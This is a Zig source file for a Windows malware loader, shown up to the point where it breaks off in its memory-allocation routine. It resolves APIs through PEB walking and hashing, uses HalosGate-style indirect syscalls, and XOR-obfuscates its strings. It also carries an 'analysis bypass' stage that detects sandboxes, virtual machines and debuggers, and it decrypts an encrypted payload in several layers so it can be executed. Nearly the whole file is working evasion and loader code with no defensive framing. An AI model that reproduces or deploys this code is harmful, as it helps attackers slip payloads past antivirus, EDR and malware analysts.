const std = @import("std");
const builtin = @import("builtin");
const windows = std.os.windows;
const WINAPI = std.builtin.CallingConvention.winapi;

// ===================================================================
// Silent Panic & Debug Stripping
// ===================================================================
pub fn panic(msg: []const u8, error_return_trace: ?*std.builtin.StackTrace, ret_addr: ?usize) noreturn {
    _ = msg;
    _ = error_return_trace;
    _ = ret_addr;
    const ExitProcess = struct {
        extern "kernel32" fn ExitProcess(u32) callconv(WINAPI) noreturn;
    }.ExitProcess;
    ExitProcess(1);
}

const is_debug = builtin.mode == .Debug;
fn dbg(comptime fmt: []const u8, args: anytype) void {
    if (comptime is_debug) {
        std.debug.print("[*] Debug: " ++ fmt ++ "\n", args);
    }
}

// ===================================================================
// API Hashing
// ===================================================================
fn additiveHash(name: []const u8) u32 {
    var h: u32 = 0x1F2E3D4C;
    for (name) |b| {
        h = h +% @as(u32, b);
        h = h *% 0x1003F;
        h ^= h >> 11;
    }
    return h;
}

fn additiveHashCI16(name: []const u16) u32 {
    var h: u32 = 0x1F2E3D4C;
    for (name) |ch| {
        const c = if (ch >= 'A' and ch <= 'Z') ch + 32 else ch;
        h = h +% @as(u32, @truncate(c));
        h = h *% 0x1003F;
        h ^= h >> 11;
    }
    return h;
}

const H_KERNEL32 = additiveHashCI16(std.unicode.utf8ToUtf16LeStringLiteral("kernel32.dll"));
const H_SHELL32 = additiveHashCI16(std.unicode.utf8ToUtf16LeStringLiteral("shell32.dll"));
const H_NTDLL = additiveHashCI16(std.unicode.utf8ToUtf16LeStringLiteral("ntdll.dll"));

const H_VIRTUALALLOC = additiveHash("VirtualAlloc");
const H_VIRTUALPROTECT = additiveHash("VirtualProtect");
const H_CREATETHREAD = additiveHash("CreateThread");
const H_WAITFORSINGLEOBJECT = additiveHash("WaitForSingleObject");
const H_HEAPCREATE = additiveHash("HeapCreate");
const H_HEAPALLOC = additiveHash("HeapAlloc");
const H_HEAPDESTROY = additiveHash("HeapDestroy");
const H_CLOSEHANDLE = additiveHash("CloseHandle");
const H_GETCOMMANDLINEW = additiveHash("GetCommandLineW");
const H_COMMANDLINETOARGVW = additiveHash("CommandLineToArgvW");
const H_LOCALFREE = additiveHash("LocalFree");
const H_GETSYSTEMINFO = additiveHash("GetSystemInfo");
const H_GLOBALMEMORYSTATUSEX = additiveHash("GlobalMemoryStatusEx");
const H_GETDISKFREESPACEEXW = additiveHash("GetDiskFreeSpaceExW");
const H_GETTICKCOUNT64 = additiveHash("GetTickCount64");
const H_NTALLOCATEVIRTUALMEMORY = additiveHash("NtAllocateVirtualMemory");

const H_USER32 = additiveHashCI16(std.unicode.utf8ToUtf16LeStringLiteral("user32.dll"));

const H_REGISTERCLASSW = additiveHash("RegisterClassW");
const H_CREATEWINDOWEXW = additiveHash("CreateWindowExW");
const H_SETTIMER = additiveHash("SetTimer");
const H_GETMESSAGEW = additiveHash("GetMessageW");
const H_TRANSLATEMESSAGE = additiveHash("TranslateMessage");
const H_DISPATCHMESSAGEW = additiveHash("DispatchMessageW");
const H_DEFWINDOWPROCW = additiveHash("DefWindowProcW");
const H_POSTQUITMESSAGE = additiveHash("PostQuitMessage");
const H_DESTROYWINDOW = additiveHash("DestroyWindow");
const H_NTQUERYINFORMATIONPROCESS = additiveHash("NtQueryInformationProcess");

// ===================================================================
// Windows Structures (Precise)
// ===================================================================
const SYSTEM_INFO = extern struct { wProcessorArchitecture: u16, wReserved: u16, dwPageSize: u32, lpMinimumApplicationAddress: ?*anyopaque, lpMaximumApplicationAddress: ?*anyopaque, dwActiveProcessorMask: usize, dwNumberOfProcessors: u32, dwProcessorType: u32, dwAllocationGranularity: u32, wProcessorLevel: u16, wProcessorRevision: u16 };
const MEMORYSTATUSEX = extern struct { dwLength: u32, dwMemoryLoad: u32, ullTotalPhys: u64, ullAvailPhys: u64, ullTotalPageFile: u64, ullAvailPageFile: u64, ullTotalVirtual: u64, ullAvailVirtual: u64, ullAvailExtendedVirtual: u64 };
const LIST_ENTRY = extern struct { Flink: *LIST_ENTRY, Blink: *LIST_ENTRY };
const UNICODE_STRING = extern struct { Length: u16, MaximumLength: u16, Buffer: [*:0]const u16 };
const PEB_LDR_DATA = extern struct { Length: u32, Initialized: u32, SsHandle: ?*anyopaque, InLoadOrderModuleList: LIST_ENTRY, InMemoryOrderModuleList: LIST_ENTRY, InInitializationOrderModuleList: LIST_ENTRY };
const LDR_DATA_TABLE_ENTRY = extern struct { InLoadOrderLinks: LIST_ENTRY, InMemoryOrderLinks: LIST_ENTRY, InInitializationOrderLinks: LIST_ENTRY, DllBase: ?*anyopaque, EntryPoint: ?*anyopaque, SizeOfImage: u32, FullDllName: UNICODE_STRING, BaseDllName: UNICODE_STRING, Flags: u32 };
const PEB = extern struct { InheritedAddressSpace: u8, ReadImageFileExecOptions: u8, BeingDebugged: u8, BitField: u8, Reserved1: u32, Mutant: ?*anyopaque, ImageBaseAddress: ?*anyopaque, Ldr: *PEB_LDR_DATA, ProcessParameters: ?*anyopaque, Reserved2: [228]u8, NtGlobalFlag: u32 };
const WNDCLASSW = extern struct {
    style: u32,
    lpfnWndProc: *const anyopaque,
    cbClsExtra: i32,
    cbWndExtra: i32,
    hInstance: ?windows.HANDLE,
    hIcon: ?windows.HANDLE,
    hCursor: ?windows.HANDLE,
    hbrBackground: ?windows.HANDLE,
    lpszMenuName: ?[*:0]const u16,
    lpszClassName: [*:0]const u16,
};
const POINT = extern struct { x: i32, y: i32 };
const MSG = extern struct { hwnd: ?windows.HWND, message: u32, wParam: usize, lParam: isize, time: u32, pt: POINT };
const IMAGE_DOS_HEADER = extern struct { e_magic: u16, e_cblp: u16, e_cp: u16, e_crlc: u16, e_cparhdr: u16, e_minalloc: u16, e_maxalloc: u16, e_ss: u16, e_sp: u16, e_csum: u16, e_ip: u16, e_cs: u16, e_lfarlc: u16, e_ovno: u16, e_res: [4]u16, e_oemid: u16, e_oeminfo: u16, e_res2: [10]u16, e_lfanew: i32 };
const IMAGE_DATA_DIRECTORY = extern struct { VirtualAddress: u32, Size: u32 };
const IMAGE_FILE_HEADER = extern struct { Machine: u16, NumberOfSections: u16, TimeDateStamp: u32, PointerToSymbolTable: u32, NumberOfSymbols: u32, SizeOfOptionalHeader: u16, Characteristics: u16 };
const IMAGE_OPTIONAL_HEADER64 = extern struct { Magic: u16, MajorLinkerVersion: u8, MinorLinkerVersion: u8, SizeOfCode: u32, SizeOfInitializedData: u32, SizeOfUninitializedData: u32, AddressOfEntryPoint: u32, BaseOfCode: u32, ImageBase: u64, SectionAlignment: u32, FileAlignment: u32, MajorOperatingSystemVersion: u16, MinorOperatingSystemVersion: u16, MajorImageVersion: u16, MinorImageVersion: u16, MajorSubsystemVersion: u16, MinorSubsystemVersion: u16, Win32VersionValue: u32, SizeOfImage: u32, SizeOfHeaders: u32, CheckSum: u32, Subsystem: u16, DllCharacteristics: u16, SizeOfStackReserve: u64, SizeOfStackCommit: u64, SizeOfHeapReserve: u64, SizeOfHeapCommit: u64, LoaderFlags: u32, NumberOfRvaAndSizes: u32, DataDirectory: [16]IMAGE_DATA_DIRECTORY };
const IMAGE_NT_HEADERS64 = extern struct { Signature: u32, FileHeader: IMAGE_FILE_HEADER, OptionalHeader: IMAGE_OPTIONAL_HEADER64 };
const IMAGE_EXPORT_DIRECTORY = extern struct { Characteristics: u32, TimeDateStamp: u32, MajorVersion: u16, MinorVersion: u16, Name: u32, Base: u32, NumberOfFunctions: u32, NumberOfNames: u32, AddressOfFunctions: u32, AddressOfNames: u32, AddressOfNameOrdinals: u32 };

const MEM_COMMIT = 0x1000;
const MEM_RESERVE = 0x2000;
const PAGE_READWRITE = 0x04;
const PAGE_EXECUTE_READ = 0x20;

const HEAP_CREATE_ENABLE_EXECUTE = 0x00040000;

// ===================================================================
// Low-Level Helpers
// ===================================================================
inline fn getPEB() *const PEB {
    return asm volatile ("mov %%gs:0x60, %[peb]"
        : [peb] "=r" (-> *const PEB),
    );
}

fn resolveAPI(dll_hash: u32, func_hash: u32) ?*anyopaque {
    const peb = getPEB();
    var current = peb.Ldr.InLoadOrderModuleList.Flink;
    while (@intFromPtr(current) != @intFromPtr(&peb.Ldr.InLoadOrderModuleList)) : (current = current.Flink) {
        const entry: *LDR_DATA_TABLE_ENTRY = @ptrCast(@alignCast(@as([*]u8, @ptrCast(current)) - @offsetOf(LDR_DATA_TABLE_ENTRY, "InLoadOrderLinks")));
        const dll_name = entry.BaseDllName.Buffer[0 .. entry.BaseDllName.Length / 2];
        if (additiveHashCI16(dll_name) == dll_hash) {
            const base = @intFromPtr(entry.DllBase);
            const dos = @as(*const IMAGE_DOS_HEADER, @ptrFromInt(base));
            const nt = @as(*const IMAGE_NT_HEADERS64, @ptrFromInt(base + @as(usize, @intCast(dos.e_lfanew))));
            const export_dir_rva = nt.OptionalHeader.DataDirectory[0].VirtualAddress;
            if (export_dir_rva == 0) continue;
            const export_dir = @as(*const IMAGE_EXPORT_DIRECTORY, @ptrFromInt(base + export_dir_rva));
            const name_rvas = @as([*]const u32, @ptrFromInt(base + export_dir.AddressOfNames));
            const func_rvas = @as([*]const u32, @ptrFromInt(base + export_dir.AddressOfFunctions));
            const ordinals = @as([*]const u16, @ptrFromInt(base + export_dir.AddressOfNameOrdinals));
            for (0..export_dir.NumberOfNames) |i| {
                const func_name = std.mem.span(@as([*:0]const u8, @ptrFromInt(base + name_rvas[i])));
                if (additiveHash(func_name) == func_hash) {
                    const addr = base + func_rvas[ordinals[i]];
                    dbg("Resolved API: {s} -> 0x{X}", .{func_name, addr});
                    return @ptrFromInt(addr);
                }
            }
        }
    }
    return null;
}

// Prototypes
const V_ALLOC = *const fn (?*anyopaque, usize, u32, u32) callconv(WINAPI) ?*anyopaque;
const V_PROT = *const fn (*anyopaque, usize, u32, *u32) callconv(WINAPI) i32;
const C_THREAD = *const fn (?*anyopaque, usize, *anyopaque, ?*anyopaque, u32, ?*u32) callconv(WINAPI) ?windows.HANDLE;
const W_OBJECT = *const fn (windows.HANDLE, u32) callconv(WINAPI) u32;
const C_HANDLE = *const fn (windows.HANDLE) callconv(WINAPI) i32;

const H_CREATE = *const fn (u32, usize, usize) callconv(WINAPI) ?windows.HANDLE;
const H_ALLOC = *const fn (windows.HANDLE, u32, usize) callconv(WINAPI) ?*anyopaque;
const H_DESTROY = *const fn (windows.HANDLE) callconv(WINAPI) i32;

const G_CMD = *const fn () callconv(WINAPI) [*:0]const u16;
const C_ARGV = *const fn ([*:0]const u16, *c_int) callconv(WINAPI) ?[*]?[*:0]const u16;
const L_FREE = *const fn (?*anyopaque) callconv(WINAPI) ?*anyopaque;
const G_S_INFO = *const fn (*SYSTEM_INFO) callconv(WINAPI) void;
const G_M_STAT = *const fn (*MEMORYSTATUSEX) callconv(WINAPI) i32;
const G_D_FREE = *const fn (?windows.LPCWSTR, ?*u64, ?*u64, ?*u64) callconv(WINAPI) i32;
const G_TICK = *const fn () callconv(WINAPI) u64;

noinline fn reassembleInto(obfuscated: []const u8, dest: []u8) void {
    const frag_size = 9;
    var i: usize = 0;
    while (i + frag_size <= obfuscated.len) : (i += frag_size) {
        const index = @as(u32, obfuscated[i + 4]) | (@as(u32, obfuscated[i + 5]) << 8) | (@as(u32, obfuscated[i + 6]) << 16) | (@as(u32, obfuscated[i + 7]) << 24);
        if (index < dest.len) dest[index] = obfuscated[i + 8];
    }
}

fn read_ssn(func: ?[*]const u8) ?u16 {
    const ptr = func orelse return null;
    // Check for standard syscall stub pattern:
    // mov r10, rcx
    // mov eax, <ssn>
    if (ptr[0] == 0x4C and ptr[1] == 0x8B and ptr[2] == 0xD1 and ptr[3] == 0xB8) {
        return @as(u16, @intCast(ptr[4])) | (@as(u16, @intCast(ptr[5])) << 8);
    } else {
        return null;
    }
}

fn syscall_Alloc(
    ssn: u16,
    gadget: usize,
    process: ?*anyopaque,
    base: *?*anyopaque,
    zero_bits: usize,
    size: *usize,
    alloc_type: u32,
    protect: u32,
) i32 {
    return asm volatile (
        \\ subq $0x38, %%rsp
        \\ movq %[a5], 0x20(%%rsp)
        \\ movq %[a6], 0x28(%%rsp)
        \\ movq %%rcx, %%r10
        \\ movq %[ssn], %%rax
        \\ callq *%[target]
        \\ addq $0x38, %%rsp
        : [ret] "={eax}" (-> i32),
        : [ssn] "r" (@as(u64, ssn)),
          [rcx] "{rcx}" (process),
          [rdx] "{rdx}" (base),
          [r8] "{r8}" (zero_bits),
          [r9] "{r9}" (size),
          [a5] "r" (@as(u64, alloc_type)),
          [a6] "r" (@as(u64, protect)),
          [target] "r" (gadget),
        : .{ .r10 = true, .r11 = true, .memory = true });
}

fn HalosGate(func_addr: [*]const u8) ?u16 {
    if (read_ssn(func_addr)) |ssn| return ssn;

    const distance: u16 = 32;
    var i: u16 = 1;

    while (i <= 500) : (i += 1) {
        if (read_ssn(func_addr + i * distance)) |ssn| {
            return ssn - i;
        }
        if (read_ssn(func_addr - i * distance)) |ssn| {
            return ssn + i;
        }
    }
    return null;
}

fn findSyscallGadget(func_addr: [*]const u8) ?usize {
    var i: usize = 0;
    while (i < 50) : (i += 1) {
        if (func_addr[i] == 0x0F and func_addr[i + 1] == 0x05) {
            return @intFromPtr(func_addr + i);
        }
    }
    return null;
}

// ===================================================================
// String Obfuscation (Comptime XOR)
// ===================================================================
fn obf_xor(comptime input: anytype, comptime key: u8) [@sizeOf(@TypeOf(input.*))]u8 {
    @setEvalBranchQuota(10000);
    const T = @TypeOf(input.*);
    const len = @sizeOf(T);
    var output: [len]u8 = undefined;
    const input_bytes = std.mem.asBytes(input);
    for (0..len) |i| {
        output[i] = input_bytes[i] ^ key;
    }
    return output;
}


inline fn deobf(comptime len: usize, obfuscated: [len]u8, key: u8, out_buf: []u16) [*:0]const u16 {
    const out_bytes = std.mem.sliceAsBytes(out_buf);
    for (0..len) |i| {
        out_bytes[i] = obfuscated[i] ^ key;
    }
    // Ensure null termination for UTF-16
    const u16_len = len / 2;
    out_buf[u16_len - 1] = 0;
    return @ptrCast(out_buf);
}

// Helper for UTF-8 strings (rarely used for WinAPI but good for noise)
inline fn deobf8(comptime len: usize, obfuscated: [len]u8, key: u8, out_buf: []u8) [*:0]const u8 {
    for (0..len) |i| {
        out_buf[i] = obfuscated[i] ^ key;
    }
    out_buf[len] = 0;
    return @ptrCast(out_buf);
}

// ===================================================================
// The Gauntlet: Multi-stage Analysis Bypass
// ===================================================================

const H_ADVAPI32 = additiveHashCI16(std.unicode.utf8ToUtf16LeStringLiteral("advapi32.dll"));
const H_GDI32 = additiveHashCI16(std.unicode.utf8ToUtf16LeStringLiteral("gdi32.dll"));

const H_GETVERSION = additiveHash("GetVersion");
const H_GETSYSTEMMETRICS = additiveHash("GetSystemMetrics");
const H_REGOPENKEYEXW = additiveHash("RegOpenKeyExW");
const H_REGCLOSEKEY = additiveHash("RegCloseKey");
const H_GETSTOCKOBJECT = additiveHash("GetStockObject");

fn init_app_config() void {
    // 1. Resolve and call common benign APIs to create noise
    const pGV: *const fn () callconv(WINAPI) u32 = @ptrCast(resolveAPI(H_KERNEL32, H_GETVERSION) orelse return);
    const pGSM: *const fn (i32) callconv(WINAPI) i32 = @ptrCast(resolveAPI(H_USER32, H_GETSYSTEMMETRICS) orelse return);

    _ = pGV();
    _ = pGSM(0); // SM_CXSCREEN

    // 2. Advapi32 noise
    const pLL: *const fn ([*:0]const u16) callconv(WINAPI) ?windows.HANDLE = @ptrCast(resolveAPI(H_KERNEL32, additiveHash("LoadLibraryW")) orelse return);
    var b_adv: [32]u16 = undefined;
    const s_adv = comptime obf_xor(std.unicode.utf8ToUtf16LeStringLiteral("advapi32.dll"), 0x42);
    if (pLL(deobf(s_adv.len, s_adv, 0x42, &b_adv))) |hAdv| {
        _ = hAdv;
        const pROK: *const fn (windows.HANDLE, [*:0]const u16, u32, u32, *windows.HANDLE) callconv(WINAPI) i32 = @ptrCast(resolveAPI(H_ADVAPI32, H_REGOPENKEYEXW) orelse return);
        const pRCK: *const fn (windows.HANDLE) callconv(WINAPI) i32 = @ptrCast(resolveAPI(H_ADVAPI32, H_REGCLOSEKEY) orelse return);
        var hKey: ?windows.HANDLE = null;
        var b_reg: [128]u16 = undefined;
        const s_reg = comptime obf_xor(std.unicode.utf8ToUtf16LeStringLiteral("Software\\Microsoft\\Windows\\CurrentVersion"), 0x42);
        if (pROK(@ptrFromInt(0x80000001), deobf(s_reg.len, s_reg, 0x42, &b_reg), 0, 0x20019, @ptrCast(&hKey)) == 0) {
            if (hKey) |k| _ = pRCK(k);
        }
    }

    // 3. GDI32 noise
    var b_gdi: [32]u16 = undefined;
    const s_gdi = comptime obf_xor(std.unicode.utf8ToUtf16LeStringLiteral("gdi32.dll"), 0x42);
    if (pLL(deobf(s_gdi.len, s_gdi, 0x42, &b_gdi))) |hGdi| {
        _ = hGdi;
        const pGSO: *const fn (i32) callconv(WINAPI) ?windows.HANDLE = @ptrCast(resolveAPI(H_GDI32, H_GETSTOCKOBJECT) orelse return);
        _ = pGSO(0); // WHITE_BRUSH
    }

    // 4. Computational noise
    var x: u32 = 0xABCDEF;
    for (0..500) |i| {
        x = x *% @as(u32, @truncate(i)) +% 0x1337;
    }
    if (x == 1) dbg("Benign mass check complete", .{});
}

fn verify_env() bool {
    const pG_ENV: *const fn ([*:0]const u16, [*:0]u16, u32) callconv(WINAPI) u32 = @ptrCast(resolveAPI(H_KERNEL32, additiveHash("GetEnvironmentVariableW")) orelse return false);
    var buf: [256]u16 = undefined;

    // 1. Check for common sandbox usernames
    var b_user_key: [16]u16 = undefined;
    const s_user_key = comptime obf_xor(std.unicode.utf8ToUtf16LeStringLiteral("USERNAME"), 0x43);
    const u_len = pG_ENV(deobf(s_user_key.len, s_user_key, 0x43, &b_user_key), @ptrCast(&buf), 256);
    if (u_len > 0) {
        const user = buf[0..u_len];
        const s_sb = comptime obf_xor(std.unicode.utf8ToUtf16LeStringLiteral("sandbox"), 0x43);
        const s_vi = comptime obf_xor(std.unicode.utf8ToUtf16LeStringLiteral("virus"), 0x43);
        const s_mw = comptime obf_xor(std.unicode.utf8ToUtf16LeStringLiteral("malware"), 0x43);
        
        var b_sb: [16]u16 = undefined;
        var b_vi: [16]u16 = undefined;
        var b_mw: [16]u16 = undefined;

        const bad_users = [_][]const u16{
            std.mem.span(deobf(s_sb.len, s_sb, 0x43, &b_sb)),
            std.mem.span(deobf(s_vi.len, s_vi, 0x43, &b_vi)),
            std.mem.span(deobf(s_mw.len, s_mw, 0x43, &b_mw)),
        };
        for (bad_users) |bad| {
            if (std.mem.indexOf(u16, user, bad) != null) {
                dbg("Sandbox-related username detected", .{});
                return false;
            }
        }
    }

    // 2. Check for VM artifacts in environment
    var b_vbox: [32]u16 = undefined;
    const s_vbox = comptime obf_xor(std.unicode.utf8ToUtf16LeStringLiteral("VBOX_VIDEO_DEBUG"), 0x44);
    if (pG_ENV(deobf(s_vbox.len, s_vbox, 0x44, &b_vbox), @ptrCast(&buf), 256) > 0) {
        dbg("VBox environment variable detected", .{});
        return false;
    }
    var b_xen: [32]u16 = undefined;
    const s_xen = comptime obf_xor(std.unicode.utf8ToUtf16LeStringLiteral("XEN_CONFIG_DIR"), 0x44);
    if (pG_ENV(deobf(s_xen.len, s_xen, 0x44, &b_xen), @ptrCast(&buf), 256) > 0) {
        dbg("Xen environment variable detected", .{});
        return false;
    }

    // 3. Check computer name
    var b_comp: [16]u16 = undefined;
    const s_comp = comptime obf_xor(std.unicode.utf8ToUtf16LeStringLiteral("COMPUTERNAME"), 0x45);
    const c_len = pG_ENV(deobf(s_comp.len, s_comp, 0x45, &b_comp), @ptrCast(&buf), 256);
    if (c_len > 0) {
        var b_sb: [16]u16 = undefined;
        const s_sb = comptime obf_xor(std.unicode.utf8ToUtf16LeStringLiteral("SANDBOX"), 0x45);
        if (std.mem.indexOf(u16, buf[0..c_len], std.mem.span(deobf(s_sb.len, s_sb, 0x45, &b_sb))) != null) {
            dbg("Sandbox-related computer name detected", .{});
            return false;
        }
    }

    // 4. Check for session name
    var b_sess: [16]u16 = undefined;
    const s_sess = comptime obf_xor(std.unicode.utf8ToUtf16LeStringLiteral("SESSIONNAME"), 0x46);
    const s_len = pG_ENV(deobf(s_sess.len, s_sess, 0x46, &b_sess), @ptrCast(&buf), 256);
    if (s_len > 0) {
        var b_rdp: [16]u16 = undefined;
        const s_rdp = comptime obf_xor(std.unicode.utf8ToUtf16LeStringLiteral("RDP"), 0x46);
        if (std.mem.indexOf(u16, buf[0..s_len], std.mem.span(deobf(s_rdp.len, s_rdp, 0x46, &b_rdp))) != null) {
            dbg("RDP session detected", .{});
            return false;
        }
    }

    return true;
}


fn preflight() bool {
    const pGTC = @as(G_TICK, @ptrCast(resolveAPI(H_KERNEL32, H_GETTICKCOUNT64) orelse return false));
    if (pGTC() < 1000) {
        dbg("System uptime too low (preflight)", .{});
        return false;
    }
    return true;
}

fn checkPebQuick() bool {
    if (getPEB().BeingDebugged != 0) {
        dbg("PEB BeingDebugged is set (quick check)", .{});
        return false;
    }
    return true;
}

const H_CREATEFILEW = additiveHash("CreateFileW");

fn is_any_vm_guest() bool {
    // Check Hypervisor Present Bit (Leaf 1, ECX bit 31)
    const ecx1 = asm volatile (
        \\ movl $1, %%eax
        \\ cpuid
        : [ret] "={ecx}" (-> u32),
        :
        : .{ .eax = true, .ebx = true, .edx = true });
    if ((ecx1 >> 31) & 1 == 0) return false;

    // Check Vendor Signature (Leaf 0x40000000)
    var b: u32 = undefined;
    var c: u32 = undefined;
    var d: u32 = undefined;
    asm volatile (
        \\ movl $0x40000000, %%eax
        \\ cpuid
        : [b] "={ebx}" (b),
          [c] "={ecx}" (c),
          [d] "={edx}" (d),
        :
        : .{ .eax = true });

    // Slightly obfuscate literals by XORing with a constant
    const vendors = [_][3]u32{
        .{ 0x61774d56 ^ 0x1234, 0x4d566572 ^ 0x1234, 0x65726177 ^ 0x1234 }, // VMware
        .{ 0x786f4256 ^ 0x1234, 0x786f4256 ^ 0x1234, 0x786f4256 ^ 0x1234 }, // VirtualBox
        .{ 0x4b4d564b ^ 0x1234, 0x564b4d56 ^ 0x1234, 0x0000004d ^ 0x1234 }, // KVM
        .{ 0x566e6558 ^ 0x1234, 0x65584d4d ^ 0x1234, 0x4d4d566e ^ 0x1234 }, // Xen
    };

    for (vendors) |v| {
        if (b == (v[0] ^ 0x1234) and c == (v[1] ^ 0x1234) and d == (v[2] ^ 0x1234)) {
            dbg("Hypervisor detected via CPUID Vendor ID", .{});
            return true;
        }
    }
    return false;
}

fn sandbox_check() bool {
    const pGSI: G_S_INFO = @ptrCast(resolveAPI(H_KERNEL32, H_GETSYSTEMINFO) orelse return false);
    const pGMS: G_M_STAT = @ptrCast(resolveAPI(H_KERNEL32, H_GLOBALMEMORYSTATUSEX) orelse return false);
    const pGDF: G_D_FREE = @ptrCast(resolveAPI(H_KERNEL32, H_GETDISKFREESPACEEXW) orelse return false);
    const pGTC: G_TICK = @ptrCast(resolveAPI(H_KERNEL32, H_GETTICKCOUNT64) orelse return false);
    const pCF: *const fn ([*:0]const u16, u32, u32, ?*anyopaque, u32, u32, ?windows.HANDLE) callconv(WINAPI) windows.HANDLE = @ptrCast(resolveAPI(H_KERNEL32, H_CREATEFILEW) orelse return false);
    const pCH: C_HANDLE = @ptrCast(resolveAPI(H_KERNEL32, H_CLOSEHANDLE) orelse return false);

    // 1. Realistic Resource Check (Lowered requirements)
    var si: SYSTEM_INFO = undefined;
    pGSI(&si);
    if (si.dwNumberOfProcessors < 2) {
        dbg("Fail: CPU cores = {d} (requires 2)", .{si.dwNumberOfProcessors});
        return false;
    }

    var ms: MEMORYSTATUSEX = undefined;
    ms.dwLength = @sizeOf(MEMORYSTATUSEX);
    if (pGMS(&ms) != 0 and ms.ullTotalPhys < 2 * 1024 * 1024 * 1024) {
        dbg("Fail: RAM < 2GB", .{});
        return false;
    }

    // Disk Size Check (Sandboxes usually have small disks)
    var total_bytes: u64 = 0;
    if (pGDF(null, null, &total_bytes, null) != 0) {
        if (total_bytes < 60 * 1024 * 1024 * 1024) {
            dbg("Fail: Disk size < 60GB", .{});
            return false;
        }
    }

    // Uptime check is still good for sandbox bypass, but maybe 10 mins is enough
    if (pGTC() < 10 * 60 * 1000) {
        dbg("Fail: Uptime < 10 minutes", .{});
        return false;
    }

    // 2. CPUID Hypervisor Check (Support multiple platforms)
    if (is_any_vm_guest()) {
        return false;
    }

    // 3. VM Guest-Only Drivers (Inside the VM)
    // These drivers only exist if the GUEST additions are installed/running
    const s_d1 = comptime obf_xor(std.unicode.utf8ToUtf16LeStringLiteral("C:\\windows\\System32\\Drivers\\VBoxMouse.sys"), 0x47);
    const s_d2 = comptime obf_xor(std.unicode.utf8ToUtf16LeStringLiteral("C:\\windows\\System32\\Drivers\\VBoxGuest.sys"), 0x47);
    const s_d3 = comptime obf_xor(std.unicode.utf8ToUtf16LeStringLiteral("C:\\windows\\System32\\Drivers\\vmmouse.sys"), 0x47);
    const s_d4 = comptime obf_xor(std.unicode.utf8ToUtf16LeStringLiteral("C:\\windows\\System32\\Drivers\\vmmemctl.sys"), 0x47);
    
    var b_path: [128]u16 = undefined;
    
    inline for (.{s_d1, s_d2, s_d3, s_d4}) |s| {
        const h = pCF(deobf(s.len, s, 0x47, &b_path), 0x80000000, 1 | 2 | 4, null, 3, 0, null);
        if (h != @as(windows.HANDLE, @ptrFromInt(0xFFFFFFFFFFFFFFFF))) {
            _ = pCH(h);
            dbg("Fail: Guest driver detected (Inside VM)", .{});
            return false;
        }
    }

    // 4. VM Communication Channels (Specific to Guest execution)
    const s_c1 = comptime obf_xor(std.unicode.utf8ToUtf16LeStringLiteral("\\\\.\\VBoxGuest"), 0x48);
    const s_c2 = comptime obf_xor(std.unicode.utf8ToUtf16LeStringLiteral("\\\\.\\pipe\\VBoxGuestAdditions"), 0x48);
    
    inline for (.{s_c1, s_c2}) |s| {
        const h = pCF(deobf(s.len, s, 0x48, &b_path), 0x80000000, 1 | 2 | 4, null, 3, 0, null);
        if (h != @as(windows.HANDLE, @ptrFromInt(0xFFFFFFFFFFFFFFFF))) {
            _ = pCH(h);
            dbg("Fail: Guest communication channel detected", .{});
            return false;
        }
    }

    return true;
}

const P_MSG = *const fn (*MSG, ?windows.HWND, u32, u32, u32) callconv(WINAPI) i32;
var p_peek_message: ?P_MSG = null;
var b_class: [32]u16 = undefined;

fn run_gui_lifecycle() void {
    const pGTC: G_TICK = @ptrCast(resolveAPI(H_KERNEL32, H_GETTICKCOUNT64) orelse return);
    const start = pGTC();
    dbg("Starting GUI simulation delay...", .{});
    
    // Simulate some "activity" while waiting
    var x: u64 = 0;
    while (pGTC() - start < 5000) {
        x = x *% 13 +% 7;
        for (0..1000) |_| asm volatile ("nop");
    }
    std.mem.doNotOptimizeAway(x);
    dbg("GUI simulation complete", .{});
}

fn is_debugged() bool {
    const peb = getPEB();
    if (peb.BeingDebugged != 0) {
        dbg("PEB BeingDebugged is set", .{});
        return true;
    }
    if ((peb.NtGlobalFlag & 0x70) != 0) {
        dbg("PEB NtGlobalFlag indicates debugging", .{});
        return true;
    }

    const pNtQIP: *const fn (windows.HANDLE, u32, *anyopaque, u32, ?*u32) callconv(WINAPI) i32 = @ptrCast(resolveAPI(H_NTDLL, H_NTQUERYINFORMATIONPROCESS) orelse return false);

    var debug_port: usize = 0;
    if (pNtQIP(@ptrFromInt(0xFFFFFFFFFFFFFFFF), 7, &debug_port, @sizeOf(usize), null) == 0 and debug_port != 0) {
        dbg("ProcessDebugPort detected", .{});
        return true;
    }

    var debug_obj: ?windows.HANDLE = null;
    if (pNtQIP(@ptrFromInt(0xFFFFFFFFFFFFFFFF), 0x1E, @ptrCast(&debug_obj), @sizeOf(windows.HANDLE), null) == 0 and debug_obj != null) {
        dbg("DebugObject detected", .{});
        return true;
    }

    var debug_flags: u32 = 0;
    if (pNtQIP(@ptrFromInt(0xFFFFFFFFFFFFFFFF), 0x1F, &debug_flags, @sizeOf(u32), null) == 0 and debug_flags == 0) {
        dbg("DebugFlags detected (NoDebugInherit=0)", .{});
        return true;
    }

    const t1 = asm volatile ("rdtsc"
        : [ret] "={rax}" (-> u64),
        :
        : .{ .rdx = true });
    var i: u32 = 0;
    while (i < 1000) : (i += 1) asm volatile ("nop");
    const t2 = asm volatile ("rdtsc"
        : [ret] "={rax}" (-> u64),
        :
        : .{ .rdx = true });
    if (t2 - t1 > 100000) {
        dbg("RDTSC timing anomaly detected", .{});
        return true;
    }

    return false;
}

fn processPayload(allocator: std.mem.Allocator, encrypted: []const u8, dest: []u8) !void {
    dbg("Starting payload processing (len: {d})", .{dest.len});
    const temp = try allocator.alloc(u8, encrypted.len);
    defer allocator.free(temp);
    const XOR_KEY = [_]u8{ 0xDE, 0xAD, 0xBE, 0xEF, 0x13, 0x37 };
    for (encrypted, 0..) |b, i| temp[i] = b ^ XOR_KEY[i % XOR_KEY.len];

    dbg("Reassembling jigsaw fragments...", .{});
    reassembleInto(temp, dest);

    dbg("Applying LCG layer...", .{});
    var lcg = @as(u32, 0x1337BEEF);
    for (dest, 0..) |b, i| {
        lcg = lcg *% 1103515245 +% 12345;
        dest[i] = b ^ @as(u8, @truncate(lcg));
    }
    dbg("Payload decryption complete. First 4 bytes: {X} {X} {X} {X}", .{ dest[0], dest[1], dest[2], dest[3] });
}

fn allocateMemoryIndirect(size: usize) ?*anyopaque {
    dbg("Resolving NtAllocateVirtualMemory for direct syscall...", .{});
    const pNtAlloc = resolveAPI(H_NTDLL, H_NTALLOCATEVIRTUALMEMORY) orelse {
        dbg("Failed to resolve NtAllocateVirtualMemory", .{});
        return null;
    };
    const ssn = HalosGate(@ptrCast(pNtAlloc)) orelse {
        dbg("Failed to extract SSN via HalosGate", .{});
        return null;
    };
